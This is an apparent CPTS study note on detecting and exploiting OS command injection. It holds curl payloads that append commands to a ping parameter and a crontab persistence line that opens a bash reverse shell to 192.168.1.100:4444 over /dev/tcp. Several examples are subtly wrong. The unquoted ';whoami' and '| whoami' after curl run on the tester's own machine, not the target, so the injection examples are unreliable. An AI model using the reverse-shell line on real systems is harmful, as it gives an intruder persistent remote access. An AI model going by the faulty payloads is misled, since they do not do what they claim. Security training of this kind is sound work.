```markdown
---
tags:
  - cpts
  - penetration-testing
  - command-injection-detection
date: "2023-10-15"
status: complete
difficulty: intermediate
---

# Command Injection Detection

> **🎯 Objective:** Detect and identify OS command injection vulnerabilities in web applications.

---

## 📋 Overview

The process of detecting basic OS Command Injection vulnerabilities involves attempting to append commands through various injection methods. If the command output changes from the intended result, a vulnerability may exist. Advanced detection might require fuzzing or code reviews to build payloads for successful exploitation.

**Focus:** Basic command injections where user input is directly used in system command execution without sanitization.

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
# Identify potential injection points
curl -s http://target.com/ping?ip=127.0.0.1;whoami
```

### Service-Specific Enumeration
```bash
# Test for command injection in ping utility
ping -c 1 127.0.0.1; whoami
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Unsanitized user input used in system commands | Allows execution of arbitrary OS commands | High |
| Lack of proper validation for command inputs | Enables injection of malicious payloads | Medium |

### Misconfiguration Checklist
- [ ] User input not sanitized before use in system commands
- [ ] No validation or filtering of special characters
- [ ] Insecure default configurations allowing command execution

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Basic Command Injection
```bash
# Example payload using semicolon
curl -s http://target.com/ping?ip=127.0.0.1;whoami
```

### Attack Vector 2: Advanced Command Injection
```bash
# Example payload using pipe
curl -s http://target.com/ping?ip=127.0.0.1 | whoami
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Verify if command injection leads to privilege escalation
whoami && id
```

### Persistence & Lateral Movement
```bash
# Create a cron job for persistence
echo "*/5 * * * * /bin/bash -i >& /dev/tcp/192.168.1.100/4444 0>&1" | crontab -
```

---

## 🗺️ Exam Mental Model

```text
Command Injection Detection -> Identify Input Points -> Test Basic Injection -> Analyze Response Changes -> Confirm Injection
```

> [!SUCCESS] Command Injection Rule of Thumb
> Always test multiple injection operators and document successful vectors.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Command Injection | Monitor for unusual command execution patterns | Sanitize user inputs, validate commands, use secure configurations |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Identify input points that may be processed by system commands.
> 2. Test injection operators to see if additional commands execute.
> 3. Analyze response changes to confirm successful injection.

---

## 🔗 Related Topics

- [[web-application-security]]
- [[penetration-testing-methodology]]
- [[command-injection-exploitation]]

---

## 🧪 Practice

- [ ] HTB Room: Host Checker
- [ ] CTF Challenge: Command Injection Lab
- [ ] Reproduce exploit manually without tools
```